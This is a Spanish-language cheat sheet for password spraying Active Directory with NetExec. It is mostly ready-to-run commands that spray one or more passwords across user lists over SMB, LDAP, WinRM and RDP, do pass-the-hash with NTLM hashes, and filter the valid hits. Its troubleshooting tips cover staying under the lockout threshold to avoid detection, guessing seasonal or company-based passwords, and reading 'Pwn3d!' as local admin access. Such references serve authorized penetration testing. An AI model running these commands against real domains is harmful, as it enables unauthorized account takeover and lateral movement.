---
tags:
  - windows
  - active-directory
  - SMB
  - netexec
  - password-spraying
  - credenciales
  - bruteforce
---
## Uso

El password spraying consiste en probar una o pocas contraseñas contra muchos usuarios, en lugar del enfoque clásico de brute-force (muchas contraseñas contra un usuario). Esto evita bloqueos de cuenta al mantenerse por debajo del umbral de intentos fallidos. NetExec facilita esta técnica contra SMB, LDAP, WinRM y otros protocolos de AD.

Casos de uso principales:

- Probar contraseñas de temporada (`Summer2024!`, `Welcome1`) contra todos los usuarios del dominio
- Validar listas de usuarios exportadas de OSINT o enumeración previa
- Spray con política de dominio conocida para no bloquear cuentas

**Importante:** Respetar el lockout threshold. Siempre verificar `--pass-pol` antes.

---

## Cheat Sheet

```bash
# Obtener política de contraseñas antes de hacer spray
nxc smb <IP> -u <user> -p <pass> --pass-pol

# Spray de una sola contraseña contra lista de usuarios
nxc smb <IP> -u users.txt -p 'Password123!'

# Spray contra múltiples contraseñas (cuidado con lockout)
nxc smb <IP> -u users.txt -p passwords.txt

# Continuar sin detenerse ante errores (seguir con todos los usuarios)
nxc smb <IP> -u users.txt -p 'Password123!' --continue-on-success

# Spray via LDAP
nxc ldap <IP> -u users.txt -p 'Password123!'

# Spray via WinRM
nxc winrm <IP> -u users.txt -p 'Password123!'

# Spray via RDP
nxc rdp <IP> -u users.txt -p 'Password123!'

# Usar solo el nombre de usuario como contraseña
nxc smb <IP> -u users.txt -p users.txt --no-bruteforce

# Filtrar solo los éxitos
nxc smb <IP> -u users.txt -p 'Password123!' | grep '[+]'

# Spray con hash (pass-the-hash)
nxc smb <IP> -u users.txt -H <NTLM_hash>
```

Lectura de resultados:

```
[+]  -> Credencial válida
[-]  -> Credencial inválida
[*]  -> Información adicional
```

---

## Troubleshooting

**Cuentas bloqueadas**

- Verificar política con `--pass-pol` antes de empezar
- Si `lockout threshold` es 5, no superar 3-4 intentos por cuenta
- Añadir delay entre intentos (NetExec no tiene delay nativo, usar scripts externos o timing manual)
- Revisar el `observation window`: si es 30 min, esperar ese tiempo entre rondas de spray

**`STATUS_LOGON_FAILURE` en todos los usuarios**

- La contraseña simplemente no es válida para ningún usuario
- Intentar con variaciones: `Password1`, `Welcome123`, nombre de empresa + año

**`STATUS_ACCOUNT_LOCKED_OUT`**

- Ya se ha bloqueado alguna cuenta; detener inmediatamente
- Notificar si es un pentest autorizado para desbloquear antes de continuar

**`STATUS_PASSWORD_MUST_CHANGE`**

- La contraseña es correcta pero ha expirado
- La cuenta existe y la clave es válida; útil para reporte aunque no se pueda usar directamente

**Los resultados muestran `Pwn3d!`**

- El usuario tiene privilegios de administrador local en ese host (además de credenciales válidas)
- Indica que se puede ejecutar comandos directamente

**Lista de usuarios incorrecta**

- Si la enumeración anónima no funcionó, usar kerbrute para validar usuarios antes del spray: `kerbrute userenum --dc <IP> -d <dominio> wordlist.txt`